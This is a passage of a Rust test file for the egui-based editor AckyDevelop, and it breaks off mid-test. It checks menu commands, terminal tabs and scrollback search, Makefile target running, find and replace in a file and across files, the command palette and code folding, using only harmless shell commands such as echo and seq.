// ---- menu bar and commands (#8) -----------------------------------------

impl Harness {
    /// Pick a menu item (the menu bar itself only exists in the real app).
    fn menu(&mut self, cmd: Cmd) {
        self.app.queue(cmd);
        self.frame(vec![]);
    }

    fn docs(&mut self) -> usize {
        self.ws().editor.docs.len()
    }
}

#[test]
fn welcome_menu_greys_out_project_commands() {
    let ctx = egui::Context::default();
    let mut app = AckyDevelop::for_tests(&ctx, Settings::default());
    let state = app.command_state(&ctx);
    assert!(commands::available(Cmd::Open, &state).is_ok());
    assert!(commands::available(Cmd::Save, &state).is_err());
    assert!(commands::available(Cmd::CloseProject, &state).is_err());
    assert!(commands::available(Cmd::ClearRecent, &state).is_err());
    app.recent.touch(&std::env::temp_dir());
    assert!(commands::available(Cmd::ClearRecent, &app.command_state(&ctx)).is_ok());
    let mut actions = Vec::new();
    app.run(&ctx, Cmd::ClearRecent, &mut actions);
    assert!(app.recent.projects.is_empty());
}

#[test]
fn new_file_runs_once_from_the_menu_or_the_shortcut() {
    let mut h = Harness::new("menu-new");
    let before = h.docs();
    h.menu(Cmd::NewFile);
    assert_eq!(h.docs(), before + 1);
    h.shortcut(Key::N);
    assert_eq!(h.docs(), before + 2);
}

#[test]
fn panel_toggles_flip_once_and_update_the_ticks() {
    let mut h = Harness::new("menu-toggle");
    assert!(h.app.menu_checks().project);
    h.shortcut(Key::Num1);
    assert_eq!(h.ws().layout.side, None);
    assert!(!h.app.menu_checks().project);
    h.menu(Cmd::ToggleProject);
    assert_eq!(h.ws().layout.side, Some(SideTool::Project));
    h.menu(Cmd::ToggleTerminal);
    assert!(h.app.menu_checks().terminal != (h.ws().layout.bottom.is_none()));
}

#[test]
fn close_with_settings_in_front_closes_settings_not_the_tab() {
    let mut h = Harness::new("menu-close-settings");
    h.shortcut(Key::Comma);
    h.frame(vec![]);
    assert!(h.app.settings_ui.open && h.app.settings_ui.focused);
    let docs = h.docs();
    h.menu(Cmd::CloseTab);
    assert!(!h.app.settings_ui.open);
    assert_eq!(h.docs(), docs);
}

#[test]
fn quit_from_the_menu_asks_and_cancel_keeps_the_edit() {
    let mut h = Harness::new("menu-quit");
    h.type_text("x");
    h.menu(Cmd::Quit);
    h.settle();
    assert!(h.has_button("Save All"));
    h.click("Cancel");
    assert!(!h.app.allow_close);
    assert_eq!(h.doc_text(), "xpackage main\n");
}

#[test]
fn undo_from_the_menu_or_the_key_undoes_once() {
    let mut h = Harness::new("menu-undo");
    h.type_text("x");
    h.type_text("y");
    h.menu(Cmd::Undo);
    let after_menu = h.doc_text();
    assert_ne!(after_menu, "xypackage main\n", "menu undo did nothing");
    h.type_text("z");
    h.shortcut(Key::Z);
    assert_eq!(
        h.doc_text(),
        after_menu,
        "⌘Z undid more or less than one step"
    );
    h.menu(Cmd::Redo);
    assert_eq!(h.doc_text(), after_menu.replacen("package", "zpackage", 1));
}

#[test]
fn every_tool_tooltip_shows_its_registry_shortcut() {
    assert_eq!(BottomTool::Terminal.title(), "Terminal (⌃`)");
    assert_eq!(SideTool::Project.title(), "Project (⌘1)");
}

// ---- terminal focus and tabs (#36) --------------------------------------

#[test]
fn ctrl_backtick_focuses_the_terminal_then_hides_it() {
    let mut h = Harness::new("term-focus");
    h.ws().layout.bottom = None;
    h.frame(vec![]);
    h.menu(Cmd::ToggleTerminal);
    h.frame(vec![]);
    assert_eq!(h.ws().layout.bottom, Some(BottomTool::Terminal));
    let ctx = h.ctx.clone();
    assert!(
        h.ws().terminal.has_focus(&ctx),
        "⌃` should focus the new shell"
    );
    h.menu(Cmd::ToggleTerminal);
    assert_eq!(h.ws().layout.bottom, None, "⌃` from the terminal hides it");
}

#[test]
fn command_f_in_the_terminal_searches_its_scrollback() {
    let mut h = Harness::new("term-find");
    h.ws().layout.bottom = None;
    h.frame(vec![]);
    h.menu(Cmd::ToggleTerminal);
    h.frame(vec![]);
    let ctx = h.ctx.clone();
    assert!(h.ws().terminal.has_focus(&ctx));
    h.menu(Cmd::Find);
    h.frame(vec![]);
    h.frame(vec![]);
    assert!(h.ws().terminal.find.open, "the terminal's bar opens");
    assert!(!h.ws().editor.find.open, "not the editor's");
    assert!(
        h.ws().terminal.has_focus(&ctx),
        "the bar's field counts as the terminal, so ⌘G and ⌘W stay there"
    );
    // Something to find: the shell prints it. Typed only at the prompt:
    // zsh throws away what arrives just before it reads its line, as the
    // shell tests found (#47).
    fn session(h: &mut Harness) -> &mut crate::terminal::session::Session {
        h.ws().terminal.tabs[0].session.as_mut().unwrap()
    }
    h.until("the shell's prompt", |h| session(h).at_prompt());
    std::thread::sleep(std::time::Duration::from_millis(200));
    session(&mut h).write(b"echo found-$((40+2))\r");
    h.type_text("found-42");
    let start = std::time::Instant::now();
    while session(&mut h).find_count().0 == 0 {
        // On a failure, what the shell showed says why.
        let screen = session(&mut h).screen_lines();
        assert!(
            start.elapsed() < std::time::Duration::from_secs(15),
            "found-42 never came: {screen:#?}"
        );
        std::thread::sleep(std::time::Duration::from_millis(20));
        h.frame(vec![]);
    }
    let count = |h: &mut Harness| session(h).find_count();
    assert_eq!(
        count(&mut h).0,
        1,
        "found in the output, not the typed command"
    );
    h.menu(Cmd::FindNext);
    assert_eq!(count(&mut h), (1, Some(0)), "⌘G selects it");
    // ⌘G is available from the bar; Esc closes it and stops the search.
    let state = h.app.command_state(&ctx);
    assert!(crate::commands::available(Cmd::FindNext, &state).is_ok());
    assert!(
        crate::commands::available(Cmd::Replace, &state).is_err() || state.has_doc,
        "no replace in a terminal"
    );
    h.key_with(Key::Escape, Modifiers::NONE);
    assert!(!h.ws().terminal.find.open);
    h.frame(vec![]);
    assert!(
        h.ws().terminal.has_focus(&ctx),
        "Esc returns to the terminal"
    );
}

#[test]
fn dragging_the_terminal_scroll_bar_moves_through_history() {
    let mut h = Harness::new("term-scrollbar");
    h.frame(vec![]);
    let ctx = h.ctx.clone();
    let settings = h.app.settings.terminal.clone();
    h.ws()
        .terminal
        .open_session(&ctx, "lines", None, Some("seq 1 300; sleep 30"), &settings);
    let session = |h: &mut Harness| -> (bool, Option<(u64, u64, u64)>) {
        let tab = h.ws().terminal.active_tab().unwrap();
        let s = tab.session.as_ref().unwrap();
        (s.at_bottom(), s.scrollbar())
    };
    let start = std::time::Instant::now();
    while session(&mut h).1.is_none_or(|(total, _, _)| total < 300)
        && start.elapsed() < std::time::Duration::from_secs(5)
    {
        std::thread::sleep(std::time::Duration::from_millis(20));
        h.frame(vec![]);
    }
    assert!(session(&mut h).0, "starts at the prompt");
    let rect = h.ws().terminal.active_tab().unwrap().view.rect.unwrap();
    let x = rect.right() - 4.0;
    let press = |pos, pressed| Event::PointerButton {
        pos,
        button: egui::PointerButton::Primary,
        pressed,
        modifiers: Modifiers::NONE,
    };
    // Grab the thumb at the bottom and drag it to the top.
    let from = pos2(x, rect.bottom() - 4.0);
    h.frame(vec![Event::PointerMoved(from)]);
    h.frame(vec![press(from, true)]);
    for i in 1..=10 {
        let y = rect.bottom() - 4.0 - (rect.height() * i as f32 / 10.0);
        h.frame(vec![Event::PointerMoved(pos2(x, y.max(rect.top() - 50.0)))]);
    }
    h.frame(vec![press(pos2(x, rect.top() - 50.0), false)]);
    let (at_bottom, bar) = session(&mut h);
    assert!(!at_bottom, "dragged up into history");
    assert_eq!(bar.unwrap().1, 0, "at the top of the scrollback");
    assert!(
        h.ws()
            .terminal
            .active_tab()
            .unwrap()
            .view
            .selection
            .is_none(),
        "dragging the bar doesn't select text"
    );
}

#[test]
fn command_t_opens_a_focused_terminal_and_command_w_closes_it() {
    let mut h = Harness::new("term-tabs");
    h.frame(vec![]);
    let docs = h.docs();
    let tabs = h.ws().terminal.tabs.len();
    h.menu(Cmd::NewTerminal);
    h.frame(vec![]);
    assert_eq!(h.ws().terminal.tabs.len(), tabs + 1);
    let ctx = h.ctx.clone();
    assert!(h.ws().terminal.has_focus(&ctx));
    h.menu(Cmd::CloseTab);
    assert_eq!(
        h.ws().terminal.tabs.len(),
        tabs,
        "⌘W closes the terminal tab"
    );
    assert_eq!(h.docs(), docs, "…and not the editor tab");
}

// ---- Makefile actions (#24) ----------------------------------------------

#[test]
fn hammer_offers_to_create_a_missing_makefile() {
    let mut h = Harness::new("make-create");
    h.app.handle(&h.ctx.clone(), Action::OpenMakefile);
    h.frame(vec![]);
    h.settle();
    assert!(h.has_button("Create"));
    h.click("Cancel");
    assert!(!h.dir.join("Makefile").exists(), "Cancel creates nothing");

    h.app.handle(&h.ctx.clone(), Action::OpenMakefile);
    h.frame(vec![]);
    h.settle();
    h.click("Create");
    let made = fs::read_to_string(h.dir.join("Makefile")).unwrap();
    assert!(made.contains("all:"), "{made}");
    let made_path = h.dir.join("Makefile");
    let active = h.ws().editor.active_path().map(Path::to_path_buf);
    assert_eq!(active, Some(made_path));
}

#[test]
fn hammer_opens_an_existing_makefile() {
    let mut h = Harness::with_files("make-open", &[("makefile", "all:\n\techo hi\n")]);
    h.menu(Cmd::OpenMakefile);
    h.frame(vec![]);
    let active = h.ws().editor.active_path().map(Path::to_path_buf);
    assert_eq!(active, Some(h.dir.join("makefile")));
}

#[test]
fn a_target_runs_typed_into_a_new_named_terminal_that_stays_open() {
    let mut h = Harness::with_files(
        "make-run",
        &[("Makefile", "hello:\n\t@echo made-$$((40+2))\n")],
    );
    h.frame(vec![]);
    let tabs = h.ws().terminal.tabs.len();
    h.app
        .handle(&h.ctx.clone(), Action::RunMakeTarget("hello".into()));
    assert_eq!(h.ws().terminal.tabs.len(), tabs + 1, "a new tab every time");
    for _ in 0..600 {
        h.frame(vec![]);
        let tab = h.ws().terminal.tabs.last_mut().unwrap();
        let shown = tab
            .session
            .as_mut()
            .unwrap()
            .screen_lines()
            .iter()
            .any(|l| l == "made-42");
        if shown {
            assert_eq!(tab.label(), "hello");
            assert!(tab.exited().is_none(), "the shell stays open after make");
            return;
        }
        std::thread::sleep(std::time::Duration::from_millis(10));
    }
    panic!("make's output never appeared");
}

#[test]
fn makefiles_get_real_tabs_even_when_inserting_spaces() {
    let mut h = Harness::with_files("make-tabs", &[("Makefile", "all:\n")]);
    h.app.settings.editor.insert_spaces = true;
    let path = h.dir.join("Makefile");
    h.ws().editor.open(&path);
    h.ws().editor.focus_active();
    h.frame(vec![]);
    h.frame(vec![]);
    h.frame(vec![Event::Key {
        key: Key::Tab,
        physical_key: None,
        pressed: true,
        repeat: false,
        modifiers: Modifiers::NONE,
    }]);
    assert!(h.doc_text().starts_with('\t'), "{:?}", h.doc_text());
    // The same key in a Go file follows the setting.
    let go = h.dir.join("main.go");
    h.ws().editor.open(&go);
    h.ws().editor.focus_active();
    h.frame(vec![]);
    h.frame(vec![]);
    h.frame(vec![Event::Key {
        key: Key::Tab,
        physical_key: None,
        pressed: true,
        repeat: false,
        modifiers: Modifiers::NONE,
    }]);
    assert!(h.doc_text().starts_with(' '), "{:?}", h.doc_text());
}

#[test]
fn the_make_dropdown_lists_targets_and_runs_the_one_picked() {
    let mut h = Harness::with_files(
        "make-dropdown",
        &[(
            "Makefile",
            ".PHONY: build\nbuild: ## Build it\n\t@true\n\nlint:\n\t@true\n",
        )],
    );
    let tabs = h.ws().terminal.tabs.len();
    h.click(&format!("make {}", egui_phosphor::regular::CARET_DOWN));
    h.settle();
    assert!(
        h.has_button("build") && h.has_button("lint"),
        "targets listed"
    );
    h.click("lint");
    assert_eq!(h.ws().terminal.tabs.len(), tabs + 1);
    assert_eq!(h.ws().terminal.tabs.last().unwrap().label(), "lint");
}

#[test]
fn a_marked_target_waits_at_the_prompt_for_its_arguments() {
    let mut h = Harness::with_files(
        "make-edit",
        &[(
            "Makefile",
            "# ackyDevelop: param\ncommit: ## Commit it\n\t@echo made-$$((40+2))-$(M)\n\nlint:\n\t@true\n",
        )],
    );
    h.frame(vec![]);
    let tabs = h.ws().terminal.tabs.len();
    h.click(&format!("make {}", egui_phosphor::regular::CARET_DOWN));
    h.settle();
    assert!(h.has_button("lint"), "only marked targets say so");
    h.click_containing("Edit before running");
    h.settle();
    assert!(!h.has_button("lint"), "the menu closes");
    assert_eq!(h.ws().terminal.tabs.len(), tabs + 1);
    assert_eq!(h.ws().terminal.tabs.last().unwrap().label(), "commit");
    let shown = |h: &mut Harness, what: &str| {
        let tab = h.ws().terminal.tabs.last_mut().unwrap();
        let lines = tab.session.as_mut().unwrap().screen_lines();
        lines.iter().any(|l| l.contains(what))
    };
    h.until("the command at the prompt", |h| shown(h, "make commit"));
    // It waits: give it time to have run.
    for _ in 0..50 {
        h.frame(vec![]);
        std::thread::sleep(std::time::Duration::from_millis(10));
    }
    assert!(!shown(&mut h, "made-42"), "not run until Enter");
    // Typing goes to that terminal, after the command.
    h.type_line("M=hi");
    h.until("make's output", |h| shown(h, "made-42-hi"));
}

// ---- find and replace in a file (#29) ----------------------------------

impl Harness {
    fn key_with(&mut self, key: Key, modifiers: Modifiers) {
        self.frame(vec![Event::Key {
            key,
            physical_key: None,
            pressed: true,
            repeat: false,
            modifiers,
        }]);
    }

    fn selected(&mut self) -> String {
        let doc = self.ws().editor.active_doc().unwrap();
        let sel = doc.selection();
        doc.text.chars().skip(sel.start).take(sel.len()).collect()
    }

    fn selection(&mut self) -> std::ops::Range<usize> {
        self.ws().editor.active_doc().unwrap().selection()
    }
}

fn find_project(name: &str) -> Harness {
    let mut h = Harness::with_files(
        name,
        &[(
            "words.txt",
            "alpha beta\nAlpha gamma\nalphabet\nbeta alpha\n",
        )],
    );
    let path = h.dir.join("words.txt");
    h.ws().editor.open(&path);
    h.ws().editor.focus_active();
    h.frame(vec![]);
    h.frame(vec![]);
    h
}

#[test]
fn find_selects_matches_as_you_type_and_enter_moves_on() {
    let mut h = find_project("find-type");
    h.menu(Cmd::Find);
    h.frame(vec![]);
    assert!(h.ws().editor.find.open);
    h.type_text("alpha");
    assert_eq!(h.selection(), 0..5, "first match selected while typing");
    let marks = h.ws().editor.active_doc().unwrap().view_find_marks();
    assert_eq!(
        marks.len(),
        4,
        "case-insensitive: alpha, Alpha, alpha(bet), alpha"
    );
    h.key_with(Key::Enter, Modifiers::NONE);
    assert_eq!(h.selection(), 11..16);
    h.key_with(Key::Enter, Modifiers::SHIFT);
    assert_eq!(h.selection(), 0..5, "⇧Enter goes back");
    h.key_with(Key::Enter, Modifiers::SHIFT);
    assert_eq!(h.selection(), 37..42, "and wraps to the last");
    // ⌘G works from the menu too.
    h.menu(Cmd::FindNext);
    assert_eq!(h.selection(), 0..5);
    // Esc closes the bar, keeping the match selected.
    h.key_with(Key::Escape, Modifiers::NONE);
    assert!(!h.ws().editor.find.open);
    assert_eq!(h.selection(), 0..5);
}

#[test]
fn find_options_and_regex_errors() {
    let mut h = find_project("find-options");
    h.menu(Cmd::Find);
    h.frame(vec![]);
    h.ws().editor.find.query.match_case = true;
    h.ws().editor.find.query.whole_word = true;
    h.type_text("alpha");
    let n = h.ws().editor.active_doc().unwrap().view_find_marks().len();
    assert_eq!(n, 2, "exact case, whole words only");
    h.ws().editor.find.query.regex = true;
    h.ws().editor.find.query.text = "(alpha".into();
    h.frame(vec![]);
    let ed = &mut h.ws().editor;
    let docref = &ed.docs[ed.active];
    let err = ed.find.matches(docref).unwrap_err();
    assert!(err.starts_with("Invalid regex"), "{err}");
}

#[test]
fn opening_find_with_a_selection_searches_for_it() {
    let mut h = find_project("find-seed");
    h.ws()
        .editor
        .docs
        .last_mut()
        .unwrap()
        .select_and_show(6..10); // "beta"
    h.menu(Cmd::Find);
    assert_eq!(h.ws().editor.find.query.text, "beta");
}

#[test]
fn replace_one_then_all_and_one_undo_reverts_all() {
    let mut h = find_project("find-replace");
    h.menu(Cmd::Replace);
    h.frame(vec![]);
    assert!(h.ws().editor.find.replace);
    h.type_text("beta");
    assert_eq!(h.selected(), "beta");
    h.ws().editor.find.replacement = "BETA".into();
    let ed = &mut h.ws().editor;
    let doc = &mut ed.docs[ed.active];
    ed.find.replace_one(doc);
    assert_eq!(doc.text, "alpha BETA\nAlpha gamma\nalphabet\nbeta alpha\n");
    assert_eq!(doc.selection(), 32..36, "moved on to the next match");
    // Replace All with regex groups.
    ed.find.query = crate::find::Query {
        text: r"(\w+)a\b".into(),
        regex: true,
        match_case: true,
        ..Default::default()
    };
    ed.find.replacement = "<$1>".into();
    let n = ed.find.replace_all(doc);
    assert_eq!(n, 5);
    assert_eq!(
        doc.text,
        "<alph> BETA\n<Alph> <gamm>\nalphabet\n<bet> <alph>\n"
    );
    // Back in the text (Esc), one ⌘Z undoes the whole Replace All.
    h.frame(vec![]);
    h.key_with(Key::Escape, Modifiers::NONE);
    h.frame(vec![]);
    h.menu(Cmd::Undo);
    assert_eq!(
        h.doc_text(),
        "alpha BETA\nAlpha gamma\nalphabet\nbeta alpha\n",
        "one undo reverts Replace All"
    );
}

#[test]
fn go_to_line_moves_the_caret() {
    let mut h = find_project("goto");
    h.menu(Cmd::GoToLine);
    h.frame(vec![]);
    h.type_text("3");
    assert_eq!(h.ws().editor.go_to_line.as_deref(), Some("3"));
    h.key_with(Key::Enter, Modifiers::NONE);
    h.frame(vec![]);
    assert!(h.ws().editor.go_to_line.is_none());
    assert_eq!(h.selection(), 23..23, "start of line 3");
}

// ---- find and replace in files (#29) ------------------------------------

impl Harness {
    /// Run frames until the project search has finished.
    fn wait_for_search(&mut self) {
        for _ in 0..500 {
            self.frame(vec![]);
            if !self.ws().search.is_running() && !self.ws().search.rerun {
                self.frame(vec![]);
                return;
            }
            std::thread::sleep(std::time::Duration::from_millis(10));
        }
        panic!("search didn't finish");
    }

    /// Press the first button whose label contains `text`.
    fn click_containing(&mut self, text: &str) {
        let node = self
            .nodes
            .iter()
            .find(|(_, n)| {
                n.role() == accesskit::Role::Button
                    && n.label().or(n.value()).is_some_and(|l| l.contains(text))
            })
            .map(|(id, _)| *id)
            .unwrap_or_else(|| panic!("no button containing “{text}”"));
        self.frame(vec![Event::AccessKitActionRequest(
            accesskit::ActionRequest {
                action: accesskit::Action::Click,
                target_tree: accesskit::TreeId::ROOT,
                target_node: node,
                data: None,
            },
        )]);
        self.frame(vec![]);
    }
}

fn files_project(name: &str) -> Harness {
    Harness::with_files(
        name,
        &[
            ("a/one.go", "package a\n\nvar needle = 1\n"),
            ("b/two.go", "package b // needle\n"),
            ("c/three.go", "package c // needle\n"),
            ("node_modules/x/i.js", "needle\n"),
        ],
    )
}

#[test]
fn find_in_files_searches_unsaved_buffers_and_closed_files() {
    let mut h = files_project("fif-search");
    // An unsaved edit in main.go adds a match that isn't on disk.
    h.type_text("// needle ");
    h.menu(Cmd::FindInFiles);
    assert_eq!(h.ws().layout.bottom, Some(BottomTool::Find));
    h.frame(vec![]);
    h.type_text("needle");
    h.wait_for_search();
    let found: Vec<String> = h
        .ws()
        .search
        .results
        .iter()
        .map(|f| f.path.file_name().unwrap().to_string_lossy().into_owned())
        .collect();
    let mut sorted = found.clone();
    sorted.sort();
    assert_eq!(
        sorted,
        ["main.go", "one.go", "three.go", "two.go"],
        "node_modules skipped"
    );
    let main = h
        .ws()
        .search
        .results
        .iter()
        .find(|f| f.path.ends_with("main.go"))
        .unwrap();
    assert!(
        main.stamp.is_none(),
        "main.go was searched from the unsaved buffer"
    );
}

#[test]
fn clicking_a_result_opens_the_file_with_the_match_selected() {
    let mut h = files_project("fif-open");
    h.menu(Cmd::FindInFiles);
    h.frame(vec![]);
    h.type_text("needle");
    h.wait_for_search();
    h.click_containing("var needle = 1");
    let path = h.dir.join("a/one.go");
    let active = h.ws().editor.active_path().map(Path::to_path_buf);
    assert_eq!(active, Some(path));
    assert_eq!(h.selected(), "needle");
}

#[test]
fn replace_in_files_edits_open_files_writes_closed_ones_and_skips_outside_changes() {
    let mut h = files_project("fif-replace");
    let one = h.dir.join("a/one.go");
    h.ws().editor.open(&one);
    h.frame(vec![]);
    h.menu(Cmd::FindInFiles);
    h.frame(vec![]);
    h.type_text("needle");
    h.wait_for_search();
    // Leave c/three.go out; change b/two.go behind the editor's back.
    let three = h.dir.join("c/three.go");
    h.ws().search.excluded.insert(three.clone());
    std::thread::sleep(std::time::Duration::from_millis(20));
    fs::write(
        h.dir.join("b/two.go"),
        "package b // needle, edited elsewhere\n",
    )
    .unwrap();
    h.ws().search.replace = true;
    h.ws().search.replacement = "pin".into();
    h.frame(vec![]);
    h.click_containing("Replace in 2 files");
    h.settle();
    h.click("Replace");
    // The open file changed in the editor, unsaved and undoable.
    let doc = h
        .ws()
        .editor
        .docs
        .iter()
        .find(|d| d.path.as_deref() == Some(one.as_path()))
        .unwrap();
    assert_eq!(doc.text, "package a\n\nvar pin = 1\n");
    assert!(doc.is_dirty());
    assert_eq!(
        fs::read_to_string(&one).unwrap(),
        "package a\n\nvar needle = 1\n"
    );
    // The outside change survived; the unticked file too.
    assert!(
        fs::read_to_string(h.dir.join("b/two.go"))
            .unwrap()
            .contains("edited elsewhere")
    );
    assert_eq!(fs::read_to_string(&three).unwrap(), "package c // needle\n");
    let report = h.ws().search.report.clone().unwrap();
    assert!(report.contains("Replaced 1 in 1 files"), "{report}");
    assert!(report.contains("b/two.go (changed on disk)"), "{report}");
}

#[test]
fn replace_in_files_writes_unchanged_closed_files() {
    let mut h = files_project("fif-write");
    h.menu(Cmd::FindInFiles);
    h.frame(vec![]);
    h.type_text("needle");
    h.wait_for_search();
    h.ws().search.replace = true;
    h.ws().search.replacement = "pin".into();
    let (_, matches) = h.ws().search.included();
    assert_eq!(matches, 3);
    h.ws().replace_in_files();
    assert_eq!(
        fs::read_to_string(h.dir.join("b/two.go")).unwrap(),
        "package b // pin\n"
    );
    assert_eq!(
        fs::read_to_string(h.dir.join("node_modules/x/i.js")).unwrap(),
        "needle\n"
    );
}

#[test]
fn the_title_bar_find_menu_opens_find_in_files() {
    let mut h = Harness::new("find-button");
    h.click(egui_phosphor::regular::MAGNIFYING_GLASS);
    h.settle();
    h.click_containing("Find in Files");
    assert_eq!(h.ws().layout.bottom, Some(BottomTool::Find));
}

// ---- command palette (#9) ------------------------------------------------

impl Harness {
    fn press(&mut self, key: Key, modifiers: Modifiers) {
        self.frame(vec![Event::Key {
            key,
            physical_key: None,
            pressed: true,
            repeat: false,
            modifiers,
        }]);
    }
}

#[test]
fn shift_cmd_p_and_a_open_the_palette_and_esc_gives_focus_back() {
    let mut h = find_project("palette-open");
    let id = h.ws().editor.active_doc().unwrap().id;
    h.ws().editor.doc_mut(id).unwrap().select_and_show(6..10);
    h.frame(vec![]);
    let before = h.doc_text();
    let focused = h.ctx.memory(|m| m.focused());
    assert!(focused.is_some(), "the editor has focus");
    for key in [Key::P, Key::A] {
        h.press(key, Modifiers::COMMAND | Modifiers::SHIFT);
        h.frame(vec![]);
        assert!(h.app.win.palette.open, "⇧⌘{key:?} opens the palette");
        assert_eq!(h.app.win.palette.query, ">", "command mode");
        assert_ne!(
            h.ctx.memory(|m| m.focused()),
            focused,
            "its field has focus"
        );
        h.type_text("save");
        assert_eq!(h.doc_text(), before, "typing goes to the palette");
        h.key_with(Key::Escape, Modifiers::NONE);
        h.frame(vec![]);
        assert!(!h.app.win.palette.open);
        assert_eq!(h.ctx.memory(|m| m.focused()), focused, "focus back");
        assert_eq!(h.selection(), 6..10, "selection kept");
    }
}

#[test]
fn running_a_command_from_the_palette_runs_it_once_and_remembers_it() {
    let mut h = Harness::new("palette-run");
    h.ws().layout.bottom = None;
    h.frame(vec![]);
    h.menu(Cmd::CommandPalette);
    h.frame(vec![]);
    h.type_text("tgterm");
    h.key_with(Key::Enter, Modifiers::NONE);
    h.frame(vec![]);
    assert!(!h.app.win.palette.open);
    assert_eq!(
        h.ws().layout.bottom,
        Some(BottomTool::Terminal),
        "Toggle Terminal ran"
    );
    h.frame(vec![]);
    assert_eq!(
        h.ws().layout.bottom,
        Some(BottomTool::Terminal),
        "…once (a second run would hide it)"
    );
    assert_eq!(h.app.settings.palette.recent, ["view.terminal"]);
    // Reopened, it's first.
    h.menu(Cmd::CommandPalette);
    let state = h.app.command_state(&h.ctx.clone());
    let cx = crate::panels::palette::Context {
        state: &state,
        recent: &h.app.settings.palette.recent.clone(),
        recent_files: &[],
        plugins: &[],
        index: None,
        file: None,
    };
    let first = h.app.win.palette.items(&cx).remove(0);
    assert!(
        matches!(
            first,
            crate::panels::palette::Item::Command {
                cmd: Cmd::ToggleTerminal,
                ..
            }
        ),
        "{first:?}"
    );
}

#[test]
fn the_palette_goes_to_symbols_with_unsaved_edits() {
    let files = [("store.go", "package main\n\nfunc Save() {}\n")];
    let mut h = Harness::with_files("palette-symbols", &files);
    let go = |h: &mut Harness, query: &str| {
        h.menu(Cmd::CommandPalette);
        h.settle();
        h.app.win.palette.query = query.into();
        h.settle();
        h.key_with(Key::Enter, Modifiers::NONE);
        h.settle();
        assert!(!h.app.win.palette.open, "{query} found something");
    };
    let path = h.dir.join("main.go");
    h.ws().editor.open(&path);
    h.until("the index", |h| h.ws().index.shared.read().unwrap().ready);
    let end = h.doc_text().chars().count();
    let i = h.ws().editor.active;
    let typed = "\n\n// one\n// two\nfunc unsavedThing() {}\n".to_owned();
    h.ws().editor.docs[i].replace_ranges(&[(end..end, typed)], Some(0));
    h.settle();
    let want = h
        .doc_text()
        .lines()
        .position(|l| l.contains("unsavedThing"));
    go(&mut h, "@unsaved");
    assert_eq!(
        h.ws().editor.active_doc().unwrap().cursor.0,
        want.unwrap() + 1
    );
    // In a file that isn't open, and back by the project list.
    go(&mut h, "#save");
    assert_eq!(h.shown_file(), "store.go");
    assert_eq!(h.ws().editor.active_doc().unwrap().cursor.0, 3);
    go(&mut h, "#unsavedthing");
    assert_eq!(h.shown_file(), "main.go");
    // The editor has the keyboard.
    h.type_text("x");
    assert!(h.doc_text().contains("xfunc unsavedThing"));
}

#[test]
fn the_palette_from_welcome_explains_and_enter_on_disabled_does_nothing() {
    let mut h = Harness::new("palette-welcome");
    h.app.handle(&h.ctx.clone(), Action::CloseProject);
    h.frame(vec![]);
    assert!(matches!(h.app.win.screen, Screen::Welcome(_)));
    h.menu(Cmd::CommandPalette);
    h.frame(vec![]);
    h.type_text("save");
    h.frame(vec![]);
    assert!(
        h.has_button("Save (No file open)"),
        "disabled, with the reason"
    );
    h.key_with(Key::Enter, Modifiers::NONE);
    h.frame(vec![]);
    assert!(
        h.app.win.palette.open,
        "a disabled command doesn't run or close"
    );
    assert!(matches!(h.app.win.screen, Screen::Welcome(_)));
    // No results at all: Enter does nothing either.
    h.type_text("zzzzqqq");
    h.key_with(Key::Enter, Modifiers::NONE);
    assert!(h.app.win.palette.open);
    assert!(matches!(h.app.win.screen, Screen::Welcome(_)));
}

#[test]
fn go_to_file_opens_a_file_at_a_line() {
    let mut h = Harness::with_files(
        "palette-files",
        &[("internal/http/server.go", "package http\n\nfunc A() {}\n")],
    );
    h.menu(Cmd::GoToFile);
    // The list arrives from a thread.
    let start = std::time::Instant::now();
    while h.app.win.palette.files_loading() && start.elapsed() < std::time::Duration::from_secs(5) {
        std::thread::sleep(std::time::Duration::from_millis(10));
        h.frame(vec![]);
    }
    h.type_text("srv:3");
    h.key_with(Key::Enter, Modifiers::NONE);
    h.frame(vec![]);
    let doc = h.ws().editor.active_doc().unwrap();
    assert!(
        doc.path
            .as_ref()
            .unwrap()
            .ends_with("internal/http/server.go")
    );
    assert_eq!(doc.selection(), 14..14, "start of line 3");
    // `:` jumps within the current file.
    h.menu(Cmd::CommandPalette);
    h.frame(vec![]);
    h.app.win.palette.query = ":2".into();
    h.key_with(Key::Enter, Modifiers::NONE);
    assert_eq!(h.selection(), 13..13, "start of line 2");
}

#[test]
fn double_shift_opens_search_everywhere() {
    let mut h = Harness::new("palette-shift");
    for _ in 0..2 {
        h.frame(vec![Event::ModifiersChanged(Modifiers::SHIFT)]);
        h.frame(vec![Event::ModifiersChanged(Modifiers::NONE)]);
    }
    assert!(h.app.win.palette.open);
    assert_eq!(
        h.app.win.palette.scope,
        crate::panels::palette::Scope::Everything
    );
}

// ---- code folding (#28) ---------------------------------------------------

const FOLD_GO: &str =
    "package main\n\nfunc main() {\n\ta := 1\n\tb := 2\n}\n\nfunc other() {\n\tneedle()\n}\n";

fn fold_project(name: &str) -> Harness {
    let mut h = Harness::with_files(name, &[("fold.go", FOLD_GO)]);
    let path = h.dir.join("fold.go");
    h.ws().editor.open(&path);
    h.ws().editor.focus_active();
    h.frame(vec![]);
    h.frame(vec![]);
    h
}

impl Harness {
    /// The screen-reader text run that starts with `prefix`: its bounds
    /// and the width of one cell.
    fn text_run(&self, prefix: &str) -> Option<(accesskit::Rect, f64)> {
        self.nodes.iter().find_map(|(_, n)| {
            (n.role() == accesskit::Role::TextRun
                && n.value().is_some_and(|v| v.starts_with(prefix)))
            .then(|| {
                // One cell: the smallest step between characters (a tab
                // spans several).
                let p = n.character_positions().unwrap_or(&[0.0, 8.0]);
                let cell = p
                    .windows(2)
                    .map(|w| w[1] - w[0])
                    .filter(|d| *d > 0.0)
                    .fold(f32::MAX, f32::min);
                (n.bounds().unwrap(), f64::from(cell))
            })
        })
    }

    fn folded(&mut self) -> Vec<usize> {
        self.ws().editor.active_doc().unwrap().folded_lines()
    }
}

#[test]
fn fold_commands_hide_bodies_and_save_the_state() {
    let mut h = fold_project("fold-cmds");
    let doc = h.ws().editor.active;
    h.ws().editor.docs[doc].go_to_line(3);
    h.frame(vec![]);
    h.menu(Cmd::Fold);
    h.frame(vec![]);
    assert_eq!(h.folded(), [2]);
    assert!(h.text_run("\ta := 1").is_none(), "body hidden");
    assert!(h.text_run("func other").is_some());
    // Saved for next time.
    let saved = fs::read_to_string(h.dir.join(".acky/cache/folds.toml")).unwrap();
    assert!(saved.contains("\"fold.go\" = [2]"), "{saved}");
    // Close and reopen: still folded.
    let id = h.ws().editor.active_doc().unwrap().id;
    h.ws().editor.close(id);
    h.frame(vec![]);
